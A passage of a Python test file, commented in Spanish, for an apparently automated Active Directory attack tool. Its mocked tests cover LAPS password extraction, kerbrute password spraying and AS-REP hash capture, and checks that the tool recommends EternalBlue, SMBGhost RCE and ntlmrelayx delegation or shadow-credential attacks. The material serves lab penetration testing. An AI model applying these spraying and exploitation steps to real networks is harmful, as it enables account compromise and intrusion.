    assert _parse_pwd_not_required(_pnr_out) == [("svc-legacy", "enabled"), ("olduser", "disabled"), ("WS01$", "enabled")]
    assert _parse_pwd_not_required("") == []
    # LAPSv1 (usuario vacío = 15 espacios): _LAPS_HIT_RE no debe comerse la entrada (bug real);
    # el usuario vacío se normaliza a 'Administrator' (v1/ms-Mcs-AdmPwd siempre rota esa cuenta).
    assert _parse_laps_hits("Computer:PC01 User:                Password:Secr3t!") == [("PC01", "Administrator", "Secr3t!")]
    assert _parse_laps_hits("Computer:PC02 User:admin Password:Adm1nPw") == [("PC02", "admin", "Adm1nPw")]   # v2 con usuario propio

    # AD#7: _filetime_to_unix + _parse_stale_computers (pwdLastSet MUY antiguo en EQUIPOS). FILETIME
    # determinista (now_epoch se pasa, no se lee el reloj). 0 = 'cambiar en próximo login' → None.
    assert _filetime_to_unix("0") is None and _filetime_to_unix("-5") is None   # no-fecha
    assert _filetime_to_unix("abc") is None and _filetime_to_unix(None) is None   # no-entero
    # 131092128000000000 (100 ns desde 1601) = 2016-06-01 00:00:00 UTC = 1464739200 epoch unix
    assert abs(_filetime_to_unix("131092128000000000") - 1464739200) < 2, _filetime_to_unix("131092128000000000")
    _now = 1700000000   # 2023-11-14; una pwdLastSet de 2016 son ~7 años → MUY antiguo (>365 d)
    _stale_ldif = (
        "dn: CN=OLDPC,CN=Computers,DC=dom,DC=htb\n"
        "sAMAccountName: OLDPC$\n"
        "pwdLastSet: 131092128000000000\n"       # 2016 → stale
        "\n"
        "dn: CN=FRESHPC,CN=Computers,DC=dom,DC=htb\n"
        "sAMAccountName: FRESHPC$\n"
        f"pwdLastSet: {int((_now - 10*86400 + _WINDOWS_EPOCH_OFFSET) * 10_000_000)}\n"   # hace 10 d → NO stale
        "\n"
        "dn: CN=NEVER,CN=Computers,DC=dom,DC=htb\n"
        "sAMAccountName: NEVER$\n"
        "pwdLastSet: 0\n")                        # 0 → descartada
    _stale = _parse_stale_computers(_stale_ldif, _now)
    assert [n for n, _a in _stale] == ["OLDPC$"], _stale   # solo la de 2016, con '$' garantizado
    assert _stale[0][1] > 365 * 5   # ~7 años en días
    assert _parse_stale_computers("", _now) == []

    # AD#1: _parse_gpos (enumeración de GPOs; cn = GUID que pide pygpoabuse -gpo-id). Solo ENUMERA;
    # quién puede escribir se resuelve con daclread/BloodHound (SD binario, fuera de Python puro).
    _gpo_ldif = (
        "dn: CN={31B2F340-016D-11D2-945F-00C04FB984F9},CN=Policies,CN=System,DC=dom,DC=htb\n"
        "cn: {31B2F340-016D-11D2-945F-00C04FB984F9}\n"
        "displayName: Default Domain Policy\n"
        "gPCFileSysPath: \\\\dom.htb\\SysVol\\dom.htb\\Policies\\{31B2F340-016D-11D2-945F-00C04FB984F9}\n"
        "\n"
        "dn: CN={AAAA1111-2222-3333-4444-555566667777},CN=Policies,CN=System,DC=dom,DC=htb\n"
        "cn: {AAAA1111-2222-3333-4444-555566667777}\n"
        "displayName: Workstations Hardening\n"
        "gPCFileSysPath: \\\\dom.htb\\SysVol\\dom.htb\\Policies\\{AAAA1111-2222-3333-4444-555566667777}\n")
    _gpos = _parse_gpos(_gpo_ldif)
    assert len(_gpos) == 2 and _gpos[1]["name"] == "Workstations Hardening", _gpos
    assert _gpos[1]["guid"] == "{AAAA1111-2222-3333-4444-555566667777}" and _gpos[1]["path"].endswith("}")
    assert _parse_gpos("") == []
    # bloque sin cn (no es GPO) se salta; name cae al guid si no hay displayName
    assert _parse_gpos("dn: x\ncn: {GUID-ONLY}\n")[0]["name"] == "{GUID-ONLY}"

    # _surface_ad_enum en un MEMBER SERVER (is_dc=False): --users va contra el SAM LOCAL, no el
    # dominio → las 4 cuentas (Administrator/Guest/DefaultAccount/WDAGUtilityAccount) son LOCALES,
    # no "usuarios del dominio" (bug real visto en MS01/SQL01). Etiqueta y prefijo cambian.
    _ad_local = _fp("reuse", "x", [445])
    _local_out = ("SMB 10.0.0.1 445 MS01 [*] Windows 10\n"
                  "SMB 10.0.0.1 445 MS01 [+] WORKGROUP\\br086:*** \n"
                  "SMB 10.0.0.1 445 MS01 -Username- -Last PW Set- -BadPW- -Description-\n"
                  "SMB 10.0.0.1 445 MS01 Administrator 2025-01-01 0 Built-in\n"
                  "SMB 10.0.0.1 445 MS01 Guest 2025-01-01 0\n"
                  "SMB 10.0.0.1 445 MS01 DefaultAccount 2025-01-01 0\n"
                  "SMB 10.0.0.1 445 MS01 WDAGUtilityAccount 2025-01-01 0")
    _surface_ad_enum(_ad_local, "br086", "--users", _local_out, is_dc=False)
    assert any("cuentas locales (SAM)" in t and t.startswith("SAM (cred br086)") for _s, t in _ad_local["findings"]), _ad_local["findings"]
    assert not any("usuarios del dominio" in t for _s, t in _ad_local["findings"])   # NO los llama del dominio
    # la lista local NO siembra el marcador DC-only "usuarios del dominio" (si no, el salto de SMB
    # en un DC podría dispararse por una lista local de otro host que comparta el `seen`)
    _seen_local = set()
    _surface_ad_enum(_fp("reuse", "x", [445]), "br086", "--users", _local_out, seen=_seen_local, is_dc=False)
    assert "usuarios del dominio" not in _seen_local and "cuentas locales (SAM)" in _seen_local

    # _parse_pass_pol / _format_pass_pol_finding: salida REAL de `nxc --pass-pol` contra un DC
    # con política NORMAL (lockout=5, no None/0) — pedido explícito: antes esto se leía (quedaba
    # en commands.log) pero NO generaba ningún hallazgo salvo que el lockout fuera débil, así que
    # la política descubierta no aparecía en el informe (ver htb/172.16.5.5/findings.json, un
    # run real contra INLANEFREIGHT.LOCAL, para el formato exacto).
    _ppol_out = (
        "SMB  172.16.5.5  445  ACADEMY-EA-DC01  [+] Dumping password info for domain: INLANEFREIGHT\n"
        "SMB  172.16.5.5  445  ACADEMY-EA-DC01  Minimum password length: 8\n"
        "SMB  172.16.5.5  445  ACADEMY-EA-DC01  Password history length: 24\n"
        "SMB  172.16.5.5  445  ACADEMY-EA-DC01  Maximum password age: Not Set\n"
        "SMB  172.16.5.5  445  ACADEMY-EA-DC01  Password Complexity Flags: 000001\n"
        "SMB  172.16.5.5  445  ACADEMY-EA-DC01     Domain Password Complex: 1\n"
        "SMB  172.16.5.5  445  ACADEMY-EA-DC01  Minimum password age: 1 day 4 minutes \n"
        "SMB  172.16.5.5  445  ACADEMY-EA-DC01  Reset Account Lockout Counter: 30 minutes \n"
        "SMB  172.16.5.5  445  ACADEMY-EA-DC01  Locked Account Duration: 30 minutes \n"
        "SMB  172.16.5.5  445  ACADEMY-EA-DC01  Account Lockout Threshold: 5\n"
        "SMB  172.16.5.5  445  ACADEMY-EA-DC01  Forced Log off Time: Not Set")
    _ppol = _parse_pass_pol(_ppol_out)
    assert _ppol["min_len"] == "8" and _ppol["complex"] == "1" and _ppol["history"] == "24"
    assert _ppol["lockout_threshold"] == "5"
    _ppol_finding = _format_pass_pol_finding(_ppol)
    assert _ppol_finding.startswith("AD: política de contraseñas — ")
    assert "longitud mínima 8" in _ppol_finding and "complejidad activada" in _ppol_finding
    assert "bloqueo tras 5 intentos" in _ppol_finding and "30 minutes" in _ppol_finding
    assert "SIN bloqueo" not in _ppol_finding   # hay lockout de verdad: no es el caso "sin bloqueo"
    # #8: Maximum password age 'Not Set' → se marca que las contraseñas NO caducan.
    assert _ppol["max_age"] == "Not Set" and "NO caducan" in _ppol_finding, _ppol_finding
    assert "caducidad máx. 90 days" in _format_pass_pol_finding(_parse_pass_pol(
        "SMB x 445 DC Minimum password length: 8\nSMB x 445 DC Maximum password age: 90 days ")), "edad real"
    # con credencial: mismo resumen, con el prefijo "AD (cred user)" (igual que el resto de
    # hallazgos de _surface_ad_enum, p. ej. "AD (cred wwhite): N usuarios…")
    assert _format_pass_pol_finding(_ppol, prefix="AD (cred wwhite)").startswith(
        "AD (cred wwhite): política de contraseñas — ")
    # lockout None/0: el resumen lo marca explícitamente, sin inventar un umbral que no existe
    _ppol_none = _parse_pass_pol("SMB x 445 DC  Account Lockout Threshold: None")
    assert _format_pass_pol_finding(_ppol_none) == "AD: política de contraseñas — SIN bloqueo de cuentas"
    assert _format_pass_pol_finding({}) is None   # sin datos reconocibles (acceso denegado): no inventa nada
    # #19: con umbral real pero duración/reset = literal 'None'/'Not Set' (salida SAMR parcial), no
    # se imprime 'None de bloqueo' ni 'se reinicia a los None'.
    _ppol19 = {"lockout_threshold": "5", "lockout_duration": "None", "lockout_reset": "Not Set"}
    _f19 = _format_pass_pol_finding(_ppol19)
    assert "bloqueo tras 5 intentos" in _f19 and "None de bloqueo" not in _f19 and "a los None" not in _f19, _f19
    # _parse_rpcclient_dompwinfo: fallback SIN nxc/netexec (HTB Academy, "Obtaining the Password
    # Policy using rpcclient") — solo longitud mínima + complejidad, es todo lo que da el comando.
    _dompw_out = "min_password_length: 8\npassword_properties: 0x00000001\n    DOMAIN_PASSWORD_COMPLEX"
    _dompw = _parse_rpcclient_dompwinfo(_dompw_out)
    assert _dompw == {"min_len": "8", "complex": "1"}
    assert _format_pass_pol_finding(_dompw) == "AD: política de contraseñas — longitud mínima 8, complejidad activada"
    assert _parse_rpcclient_dompwinfo("") == {}   # acceso denegado: rpcclient no imprime nada reconocible

    # Grupos de dominio por sesión nula (rpcclient enumdomgroups + querygroupmem + resolución de
    # RIDs). Fixture con el formato real de un DC de HTB (INLANEFREIGHT): usuarios y grupos en la
    # MISMA salida compuesta, incluido el grupo personalizado 'Interns' (RID 0xff0 >= 1000).
    _rpc_comp = ("user:[administrator] rid:[0x1f4]\nuser:[htb-student] rid:[0x457]\n"
                 "group:[Enterprise Read-only Domain Controllers] rid:[0x1f2]\n"
                 "group:[Domain Admins] rid:[0x200]\ngroup:[Interns] rid:[0xff0]\n")
    assert _parse_rpcclient_groups(_rpc_comp) == [
        ("Enterprise Read-only Domain Controllers", "0x1f2"),
        ("Domain Admins", "0x200"), ("Interns", "0xff0")]
    assert _parse_rpcclient_groups("") == []
    assert _parse_rpcclient_group_members("\trid:[0x1f4] attr:[0x7]\n\trid:[0x457] attr:[0x7]\n") == ["0x1f4", "0x457"]
    assert _parse_rpcclient_group_members("") == []
    _rid_map = _rpc_rid_name_map(_rpc_comp)
    assert _rid_map["0x1f4"] == "administrator" and _rid_map["0x200"] == "Domain Admins"
    # _rpc_enum_groups: Domain Admins (RID admin) → miembros resueltos a nombre con severidad 'alta';
    # Interns (custom) → 'info'; RIDs de miembros que no estén en el mapa se muestran como 'RID 0x..'.
    # querygroupmem se mockea por RID; enumdomgroups ya viene en composite_out (no se vuelve a pedir).
    _real_rc_rpc = run_capture

    def _fake_rpc_gm(cmd, timeout=None, **kw):
        c = " ".join(cmd)
        if "querygroupmem 0x200" in c:
            return 0, "\trid:[0x1f4] attr:[0x7]\n"                               # administrator (en el mapa)
        if "querygroupmem 0xff0" in c:
            return 0, "\trid:[0x771] attr:[0x7]\n\trid:[0x772] attr:[0x7]\n"     # RIDs NO en el mapa
        return 0, ""
    globals()["run_capture"] = _fake_rpc_gm
    try:
        _rpcg = _fp("smb", "x", [445])
        _rpc_enum_groups(_rpcg, "10.0.0.1", _rpc_comp)
    finally:
        globals()["run_capture"] = _real_rc_rpc
    _rpcg_f = {(s, t) for s, t in _rpcg["findings"]}
    assert any(s == "info" and "3 grupos de dominio" in t and "Interns" in t for s, t in _rpcg_f)
    assert any(s == "alta" and "Domain Admins" in t and "ADMINS DEL DOMINIO" in t and "administrator" in t for s, t in _rpcg_f)
    assert any(s == "info" and "'Interns'" in t and "2 miembro(s)" in t and "RID 0x771" in t for s, t in _rpcg_f)
    # Consolidación de grupos admin con membresía IDÉNTICA (bug real reportado en vivo contra
    # HTB Forest: Domain/Enterprise/Schema Admins + GPO Creator Owners, los 4 con el único
    # miembro 'Administrator', salían como 4 'alta' casi idénticas) → ahora UN solo hallazgo
    # 'alta' que nombra los 4 grupos. Fixture con Domain Admins + Enterprise Admins, mismo
    # miembro (RID 0x1f4, en el mapa).
    _rpc_comp2 = ("user:[administrator] rid:[0x1f4]\ngroup:[Domain Admins] rid:[0x200]\n"
                  "group:[Enterprise Admins] rid:[0x207]\n")
    def _fake_rpc_gm2(cmd, timeout=None, **kw):
        return 0, "\trid:[0x1f4] attr:[0x7]\n"
    globals()["run_capture"] = _fake_rpc_gm2
    try:
        _rpcg3 = _fp("smb", "x", [445])
        _rpc_enum_groups(_rpcg3, "10.0.0.1", _rpc_comp2)
    finally:
        globals()["run_capture"] = _real_rc_rpc
    _alta3 = [t for s, t in _rpcg3["findings"] if s == "alta"]
    assert len(_alta3) == 1, _alta3   # UNA sola 'alta', no 2
    assert "Domain Admins" in _alta3[0] and "Enterprise Admins" in _alta3[0] and "administrator" in _alta3[0], _alta3
    assert "MISMA membresía" in _alta3[0] and "2 grupos" in _alta3[0], _alta3
    _rpcg2 = _fp("smb", "x", [445])
    _rpc_enum_groups(_rpcg2, "10.0.0.1", "nada reconocible\n")   # sin grupos (RestrictAnonymous): no hace nada
    assert _rpcg2["findings"] == [] and _rpcg2["steps"] == []

    # _parse_nxc_group_members: nxc ldap --groups "Grupo" imprime SOLO los miembros (uno por línea,
    # tras el prefijo 'PROTO ip puerto host'); descarta estado [*]/[+]/[-] y 'not found'.
    _grp_out = ("LDAP 10.0.0.1 389 DC01 [*] Enumerating members\n"
                "LDAP 10.0.0.1 389 DC01 administrator\nLDAP 10.0.0.1 389 DC01 lab_adm\n")
    assert _parse_nxc_group_members(_grp_out) == ["administrator", "lab_adm"]
    assert _parse_nxc_group_members("LDAP 10.0.0.1 389 DC01 [-] Group 'X' not found\n") == []
    assert _parse_nxc_group_members("") == []

    # _parse_loggedon_users: 'DOMINIO\\usuario' de `nxc smb --loggedon-users` (relleno a 25 +
    # 'logon_server: SERVIDOR'); el error de bajo privilegio no casa (no hay usuarios).
    _lou = ("SMB 10.0.0.1 445 DC01 INLANEFREIGHT\\administrator           logon_server: DC01\n"
            "SMB 10.0.0.1 445 DC01 INLANEFREIGHT\\svc_sql                 logon_server: DC01\n")
    assert _parse_loggedon_users(_lou) == ["INLANEFREIGHT\\administrator", "INLANEFREIGHT\\svc_sql"]
    assert _parse_loggedon_users("SMB 10.0.0.1 445 DC01 [-] Error enumerating logged on users") == []
    assert _parse_loggedon_users("") == []

    # _parse_kerbrute_spray: usuario de cada '[+] VALID LOGIN: user@dom:pass' (tolera color ANSI).
    _spray_out = ("2026/01/01 12:00:00 >  [+] VALID LOGIN:\t administrator@inlanefreight.local:Welcome1\n"
                  "2026/01/01 12:00:01 >  [+] VALID LOGIN:\t svc_sql@inlanefreight.local:Welcome1\n"
                  "\x1b[32m2026/01/01 12:00:02 >  [+] VALID LOGIN:\t bob@inlanefreight.local:Welcome1\x1b[0m\n")
    assert _parse_kerbrute_spray(_spray_out) == ["administrator", "svc_sql", "bob"]
    assert _parse_kerbrute_spray("Done! Tested 56 logins (0 successes)") == []
    assert _parse_kerbrute_spray("") == []
    # #31: 'VALID LOGIN WITH ERROR' (contraseña correcta pero caducada / clock skew) es un acierto
    # real — kerbrute/ropnop cmd/worker.go:80. Antes la regex no lo casaba y se descartaba.
    assert _parse_kerbrute_spray(
        "2026/01/01 > [+] VALID LOGIN WITH ERROR:\t jdoe@corp.local:Pass123\t (Password has expired)") == ["jdoe"]
    # #30: la cuenta AS-REP roastable ('has no pre auth required') la imprime kerbrute en una línea
    # SEPARADA de 'VALID USERNAME:' (ropnop session.go:180). _parse_kerbrute_users debe marcarla en
    # noauth; antes el check corría solo sobre la línea de VALID USERNAME → noauth siempre vacío.
    _ku_out = ("2026/01/01 > [+] svc_asrep@corp.local has no pre auth required. Dumping hash to crack offline:\n"
               "$krb5asrep$23$svc_asrep@CORP.LOCAL:aaaa...\n"
               "2026/01/01 > [+] VALID USERNAME:\t svc_asrep@corp.local\n"
               "2026/01/01 > [+] VALID USERNAME:\t normaluser@corp.local\n")
    # #17: captura los hashes $krb5asrep$ que kerbrute vuelca (dedup); #18: cobertura de 'Done!'.
    _ku_hashes = _parse_kerbrute_asrep_hashes(_ku_out + "\nDone! Tested 48000 usernames (2 valid) in 61.0 seconds")
    assert _ku_hashes == ["$krb5asrep$23$svc_asrep@CORP.LOCAL:aaaa..."], _ku_hashes
    assert _parse_kerbrute_coverage("Done! Tested 48000 usernames (2 valid) in 61.0 seconds") == (48000, 2)
    assert _parse_kerbrute_coverage("sin la linea Done") is None
    _ku_users, _ku_noauth = _parse_kerbrute_users(_ku_out)
    assert set(_ku_users) == {"svc_asrep", "normaluser"}, _ku_users
    assert _ku_noauth == ["svc_asrep"], _ku_noauth

    # _read_ad_users: lee <base>/ad_users.txt (ignora líneas vacías); [] sin fichero o base None.
    _ad_dir = Path(tempfile.mkdtemp())
    (_ad_dir / "ad_users.txt").write_text("administrator\njon\n\nsvc_sql\n")
    assert _read_ad_users(_ad_dir) == ["administrator", "jon", "svc_sql"]
    assert _read_ad_users(Path(tempfile.mkdtemp())) == []
    assert _read_ad_users(None) == []
    # Identidades NO-AD (SMTP/finger/web) entran en ad_users.txt para el spray pero NO cuentan como
    # "usuarios AD conocidos": no deben apagar kerbrute. Una confirmación AD las promociona.
    _na_dir = Path(tempfile.mkdtemp())
    _merge_extra_identities(str(_na_dir), ["root", "postmaster@corp.local"])
    assert sorted(_read_ad_users(_na_dir)) == ["postmaster", "root"]
    assert _read_ad_users_ad_only(_na_dir) == []
    _merge_write_ad_users(_na_dir, ["Root", "alice"])           # kerbrute/SMB confirman 'root' y 'alice'
    assert sorted(_read_ad_users_ad_only(_na_dir)) == ["alice", "root"]
    assert _read_ad_users_ad_only(None) == []

    # _spray_phase: rocía ad_users.txt con kerbrute passwordspray --safe; un acierto → hallazgo
    # crítico y la contraseña en claro (por defecto) en el paso guardado. kerbrute/run_capture mockeados.
    _real_kbbin_s, _real_rc_s = _kerbrute_bin, run_capture
    _spray_dir = Path(tempfile.mkdtemp())
    (_spray_dir / "ad_users.txt").write_text("administrator\njon\n")
    globals()["_kerbrute_bin"] = lambda: "FAKE_KB"

    def _fake_spray_rc(cmd, timeout=None, **kw):
        if cmd and "passwordspray" in cmd:
            return 0, "[+] VALID LOGIN:\t jon@inlanefreight.local:Welcome1\nDone! Tested 2 logins (1 successes)\n"
        return 0, ""
    globals()["run_capture"] = _fake_spray_rc
    _real_spray_pw = globals()["SPRAY_PASSWORDS"]
    globals()["SPRAY_PASSWORDS"] = ["Welcome1"]
    try:
        _dc_services = [{"port": 88, "name": "kerberos-sec"}, {"port": 445, "name": "microsoft-ds"}, {"port": 389, "name": "ldap"}]
        _sp, _sp_hits = _spray_phase("10.0.0.1", "inlanefreight.local", _spray_dir, _dc_services)
        _sp_nodc, _sp_nodc_hits = _spray_phase("10.0.0.1", "inlanefreight.local", _spray_dir, [{"port": 80, "name": "http"}])
    finally:
        globals()["_kerbrute_bin"], globals()["run_capture"] = _real_kbbin_s, _real_rc_s
        globals()["SPRAY_PASSWORDS"] = _real_spray_pw
    assert _sp is not None
    assert any(s == "critica" and "VÁLIDA" in t and "jon" in t for s, t in _sp["findings"])
    assert "Welcome1" in _sp["steps"][0]["output"] and "Welcome1" in _sp["steps"][0]["cmd"]   # en claro por defecto
    assert _sp_nodc is None and _sp_nodc_hits == []   # spraying por Kerberos solo contra un DC
    # TEMA 6 (retroalimentación): _spray_phase devuelve también [(usuario, contraseña), …] con
    # TODO lo que validó de verdad — run_one las suelda al pool de reutilización de la Fase 5d.
    assert _sp_hits == [("jon", "Welcome1")], _sp_hits
    # #35: un ABORT por BLOQUEO ('USER LOCKED OUT') se reporta alta/BLOQUEO; un ABORT por red/realm
    # ('Can't talk to KDC. Aborting...') NO es bloqueo → media, sin decir 'cuentas bloqueadas'.
    def _fake_spray_lock(cmd, timeout=None, **kw):
        return (1, "[!] administrator@corp.local:Welcome1 - USER LOCKED OUT and safe mode on! Aborting...\n") \
            if (cmd and "passwordspray" in cmd) else (0, "")
    def _fake_spray_neterr(cmd, timeout=None, **kw):
        return (1, "[!] NETWORK ERROR - Can't talk to KDC. Aborting...\n") \
            if (cmd and "passwordspray" in cmd) else (0, "")
    globals()["_kerbrute_bin"], globals()["SPRAY_PASSWORDS"] = (lambda: "FAKE_KB"), ["Welcome1"]
    try:
        globals()["run_capture"] = _fake_spray_lock
        _sp_lock, _sp_lock_hits = _spray_phase("10.0.0.1", "corp.local", _spray_dir, _dc_services)
        globals()["run_capture"] = _fake_spray_neterr
        _sp_net, _sp_net_hits = _spray_phase("10.0.0.1", "corp.local", _spray_dir, _dc_services)
    finally:
        globals()["_kerbrute_bin"], globals()["run_capture"] = _real_kbbin_s, _real_rc_s
        globals()["SPRAY_PASSWORDS"] = _real_spray_pw
    assert any(s == "alta" and "BLOQUEO" in t for s, t in _sp_lock["findings"]), _sp_lock["findings"]
    assert any(s == "media" and "red/KDC" in t for s, t in _sp_net["findings"]), _sp_net["findings"]
    assert _sp_lock_hits == [] and _sp_net_hits == []   # un abort no es un acierto
    assert not any("BLOQUEO" in t for _s, t in _sp_net["findings"]), _sp_net["findings"]
    # Spray cortado a mitad (Ctrl-C o timeout): --resume NO lo repite y el informe lo dice; un fallo de
    # red que kerbrute reporta sí se puede reintentar.
    _real_resume_s = globals()["RESUME"]
    _calls = []

    def _fake_spray_ctrlc(cmd, timeout=None, **kw):
        if cmd and "passwordspray" in cmd:
            _calls.append(cmd)
            raise KeyboardInterrupt
        return 0, ""

    def _fake_spray_timeout(cmd, timeout=None, **kw):
        if cmd and "passwordspray" in cmd:
            _calls.append(cmd)
            return None, "Version: dev\n[*] salida parcial"
        return 0, ""
    globals()["_kerbrute_bin"], globals()["SPRAY_PASSWORDS"] = (lambda: "FAKE_KB"), ["Otono2024"]
    try:
        for _cutter in (_fake_spray_ctrlc, _fake_spray_timeout, _fake_spray_neterr):
            _d = Path(tempfile.mkdtemp())
            (_d / "ad_users.txt").write_text("administrator\njon\n")
            globals()["RESUME"], globals()["run_capture"] = False, _cutter
            try:
                _spray_phase("10.0.0.1", "corp.local", _d, _dc_services)
            except KeyboardInterrupt:
                pass
            _calls.clear()
            globals()["RESUME"], globals()["run_capture"] = True, _fake_spray_timeout
            _again, _ = _spray_phase("10.0.0.1", "corp.local", _d, _dc_services)
            if _cutter is _fake_spray_neterr:
                assert len(_calls) == 1, _calls   # no llegó a rociar → se reintenta
            else:
                assert not _calls, _calls
                assert any("INCOMPLETO" in x for _s, x in _again["findings"]), _again["findings"]
            assert "Otono2024" not in (_d / "spray_history.json").read_text()   # solo el digest
    finally:
        globals()["_kerbrute_bin"], globals()["run_capture"] = _real_kbbin_s, _real_rc_s
        globals()["SPRAY_PASSWORDS"], globals()["RESUME"] = _real_spray_pw, _real_resume_s

    # Login fallido con rc 0: ni datos ni paso ✓ (salida real de un DC con NTLM desactivado)
    _nontlm = ("                    hostname=10.0.0.1, kerberos=False,                    \n"
               "                    baseDN                                                      \n"
               "                    None                                                        \n"
               "SMB  10.0.0.1  445  DC  [*]  x64 (name:DC) (domain:x.htb) (signing:True) (NTLM:False)\n"
               "SMB  10.0.0.1  445  DC  [-] x.htb\\: STATUS_NOT_SUPPORTED\n")
    assert not _nxc_has_data(_nontlm) and not _nxc_ok(_nontlm)

    # Reutilizar lo del spray no duplica protocolo ni pisa lo ya confirmado
    _fpa = [{"phase": "creds_provided", "proto": "reuse-smb", "steps": [], "next": [], "missing": [], "ports": [],
             "findings": [("alta", "credencial aportada válida — «a:1»")]}]
    _add_creds_footprint(_fpa, dict(_fpa[0], findings=[("alta", "credencial aportada válida — «b:2»")]))
    assert len(_fpa) == 1 and len(_fpa[0]["findings"]) == 2, _fpa

    # _parse_nxc_signing: banner de nxc smb, formato real confirmado contra un run (ver
    # fixtures de arriba, línea con '(signing:False) (SMBv1:None)'). True/False/None.
    assert _parse_nxc_signing(
        "SMB 10.0.0.1 445 DC01 [*] Windows 10 (name:DC01) (domain:X) (signing:True) (SMBv1:False)") is True
    assert _parse_nxc_signing(
        "SMB 10.129.4.104 445 FRONTDESK01 [*] Windows 10 (name:FRONTDESK01) (domain:FrontDesk01) (signing:False) (SMBv1:None)") is False
    assert _parse_nxc_signing("") is None
    assert _parse_nxc_signing("sin el patrón esperado") is None
    # #7/#10: SMBv1 habilitado desde el mismo banner (SMBv1:True = legacy inseguro; None/False = off).
    assert _parse_nxc_smbv1("SMB x 445 DC [*] Windows 7 (signing:False) (SMBv1:True)") is True
    assert _parse_nxc_smbv1("SMB x 445 DC [*] Windows 10 (signing:True) (SMBv1:None)") is None
    assert _parse_nxc_smbv1("SMB x 445 DC [*] Windows 10 (signing:True) (SMBv1:False)") is False

    # fp_smb: signing no requerido → hallazgo 'media' + metadata interna '_signing_disabled' (la
    # consume footprint_services, no se muestra). Con signing:True, nada de esto aparece.
    _real_nxcbin_sg, _real_rc_sg = nxc_bin, run_capture
    globals()["nxc_bin"] = lambda: "FAKE_NXC"

    def _fake_sg_rc(cmd, timeout=None, **kw):
        if cmd[0] == "rpcclient":
            return 1, ""
        return 0, "SMB 10.0.0.1 445 DC01 [*] Windows 10 (name:DC01) (domain:X) (signing:False) (SMBv1:None)"
    globals()["run_capture"] = _fake_sg_rc
    try:
        _sgres = fp_smb("10.0.0.1", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}], {}, False)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin_sg, _real_rc_sg
    assert any(s == "media" and "signing NO requerido" in t for s, t in _sgres["findings"])
    assert _sgres["_signing_disabled"] is True

    def _fake_sg_rc_true(cmd, timeout=None, **kw):
        if cmd[0] == "rpcclient":
            return 1, ""
        return 0, "SMB 10.0.0.1 445 DC01 [*] Windows 10 (name:DC01) (domain:X) (signing:True) (SMBv1:None)"
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_sg_rc_true
    try:
        _sgres2 = fp_smb("10.0.0.1", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}], {}, False)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin_sg, _real_rc_sg
    assert not any("signing NO requerido" in t for _s, t in _sgres2["findings"])
    assert "_signing_disabled" not in _sgres2

    # fp_smb: ms17-010 (EternalBlue)/smbghost/webdav — para CUALQUIER host SMB (no solo un DC, a
    # diferencia de Zerologon), SIN credenciales. Salidas REALES confirmadas contra el código
    # fuente de nxc (nxc/modules/ms17-010.py, smbghost.py, webdav.py — no adivinadas).
    _real_nxcbin_v, _real_rc_v = nxc_bin, run_capture

    def _fake_vuln_rc(cmd, timeout=None, **kw):
        if "-M" in cmd and "ms17-010" in cmd:
            return 0, "SMB 10.0.0.1 445 WIN7 [*] 10.0.0.1 is likely VULNERABLE to MS17-010! (Windows 7 Professional 7601 Service Pack 1)\n" \
                      "SMB 10.0.0.1 445 WIN7 Host is likely INFECTED with DoublePulsar! - XOR Key: 0x0"
        if "-M" in cmd and "smbghost" in cmd:
            return 0, "SMB 10.0.0.1 445 WIN10 Potentially vulnerable to SMBGhost (CVE-2020-0796)"
        if "-M" in cmd and "webdav" in cmd:
            return 0, "SMB 10.0.0.1 445 WIN10 WebClient Service enabled on: 10.0.0.1"
        return 0, "SMB 10.0.0.1 445 DC01 [*] Windows 10 (name:DC01) (domain:X) (signing:True) (SMBv1:None)"
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_vuln_rc
    try:
        _vres = fp_smb("10.0.0.1", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}],
                       {"smb-os-discovery": "OS: Windows 10 Pro 18362"}, False)
        _vres_nobuild = fp_smb("10.0.0.1", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}], {}, False)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin_v, _real_rc_v
    assert any(s == "critica" and "EternalBlue" in t and "DoublePulsar" in t for s, t in _vres["findings"]), _vres["findings"]
    assert any("ms17_010_eternalblue" in n for n in _vres["next"])
    assert any(s == "critica" and "SMBGhost" in t for s, t in _vres["findings"]), _vres["findings"]
    assert any("SMBGhost/scanner.py" in n for n in _vres["next"])
    # Bug real corregido: ly4k/SMBGhost es SOLO el scanner (confirmado leyendo su repo real) — el
    # informe debe decir qué hacer DESPUÉS de confirmar "vulnerable" (RCE real + LPE real), no
    # solo repetir el propio scanner de confirmación con un comentario que mentía sobre su contenido.
    assert any("chompie1337/SMBGhost_RCE_Poc" in n and "exploit.py -ip 10.0.0.1" in n for n in _vres["next"]), _vres["next"]
    assert any("danigargu/CVE-2020-0796" in n for n in _vres["next"]), _vres["next"]
    assert not any("checker.py" in n for n in _vres["next"]), _vres["next"]   # afirmación falsa, ya quitada
    # Sin build conocido (p.ej. NTLM desactivado): solo la precondición → nunca 'critica'.
    assert not any(s == "critica" and "SMBGhost" in t for s, t in _vres_nobuild["findings"]), _vres_nobuild["findings"]
    assert any(s == "media" and "no se pudo determinar el build" in t for s, t in _vres_nobuild["findings"])
    # WebClient (WebDAV) activo: ahora 'alta' (antes 'media') — abre relay HTTP→LDAPS (salta firma SMB) →
    # RBCD/Shadow Credentials, con los ntlmrelayx -t ldaps vinculados como quick-win.
    _wd_t = next((t for s, t in _vres["findings"] if s == "alta" and "WebClient" in t), None)
    assert _wd_t and "relay a LDAPS" in _wd_t and "salta la firma smb" in _wd_t.lower(), _vres["findings"]
    assert any("ldaps://DC_FQDN" in n and "--delegate-access" in n for n in _vres.get("_cmd_for", {}).get(_wd_t, [])), _vres.get("_cmd_for", {}).get(_wd_t)
    assert any("--shadow-credentials" in n for n in _vres.get("_cmd_for", {}).get(_wd_t, [])), _vres.get("_cmd_for", {}).get(_wd_t)
    # _attach_cmd: el hallazgo de SMBGhost debe traer sus 3 comandos vinculados en _cmd_for (para
    # que quick_wins los use SIEMPRE, nunca el heurístico de "primeros N del footprint" — ver el
